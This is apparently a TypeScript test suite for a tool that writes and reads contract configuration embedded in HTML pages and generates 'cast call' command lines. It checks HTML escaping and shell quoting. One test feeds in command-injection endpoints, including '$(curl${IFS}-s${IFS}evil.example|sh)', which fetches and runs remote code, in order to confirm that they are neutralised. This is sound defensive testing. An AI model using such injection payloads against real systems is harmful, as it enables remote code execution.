import assert from "node:assert/strict";
import { test } from "node:test";
import { readRecipe, writeRecipe } from "../src/core/recipe.ts";
import type { Pins } from "../src/core/target.ts";
import { ADDRESS } from "./helpers.ts";

const TWO: Pins = { default: "1", contracts: { "1": ADDRESS, "5": ADDRESS }, frame: "any" };
const page = (pins: Pins, endpoint = "https://one.invalid"): string => {
  const r = writeRecipe(pins, endpoint);
  return `<html><body><pre>x${r.text}</pre>${r.config}<script>boot()</script></body></html>`;
};

test("what a build writes, a reader reads back as the same configuration", () => {
  const html = page(TWO);

  const pins = readRecipe(html);

  assert.deepEqual(pins, TWO);
});

test("a page with no configuration element reads as none", () => {
  assert.equal(readRecipe("<html><pre>gw44: loading from chain…</pre></html>"), null);
});

test("a configuration that does not parse is an error, not none", () => {
  const open = '<script type="application/json" id="gw44-config">';
  const cases = [`${open}{`, `${open}{nope}</script>`, `${open}{"contracts":{}}</script>`];

  for (const html of cases) assert.throws(() => readRecipe(html), html);
});

test("the text names each contract and gives cast lines against the default chain's endpoint", () => {
  const { text } = writeRecipe(TWO, "https://rpc.example/key");

  assert.match(text, /chain 1 at \/1\/ from 0x/);
  assert.match(text, /chain 5 at \/5\//);
  assert.match(text, new RegExp(`cast call ${ADDRESS} 'html\\(\\)\\(string\\)' --rpc-url 'https://rpc.example/key'`));
  assert.match(text, /the document at \/1\//);
});

test("one contract is served at every path", () => {
  const { text } = writeRecipe({ default: "1", contracts: { "1": ADDRESS } }, "https://one.invalid");

  assert.match(text, /at every path/);
  assert.match(text, /the document at \/,/);
});

test("nothing written can end the script element or the text around it", () => {
  const endpoint = "https://rpc.example/</script><!--&<b>";

  const { config, text } = writeRecipe(TWO, endpoint);

  assert.equal(config.indexOf("</script>"), config.length - "</script>".length);
  assert.ok(!config.slice(0, -"</script>".length).includes("<", 1));
  assert.ok(!text.includes("<") && !text.includes(">"), text);
  assert.match(text, /&lt;\/script&gt;&lt;!--&amp;&lt;b&gt;/);
});

test("an endpoint is one quoted shell word, whatever it holds", () => {
  // The two legs' payloads from the 2026-12-13 review (A3), and a quote that would end the word.
  const cases = ["https://rpc.example/; touch /tmp/gw44-proof #", "https://rpc.example/$(curl${IFS}-s${IFS}evil.example|sh)", "https://rpc.example/it's"];

  for (const endpoint of cases) {
    const { text } = writeRecipe(TWO, endpoint);

    const quoted = `'${endpoint.replaceAll("'", "'\\''")}'`.replaceAll("&", "&amp;").replaceAll("<", "&lt;").replaceAll(">", "&gt;");
    assert.equal(text.split(`--rpc-url ${quoted} --json`).length, 3, endpoint);
  }
});
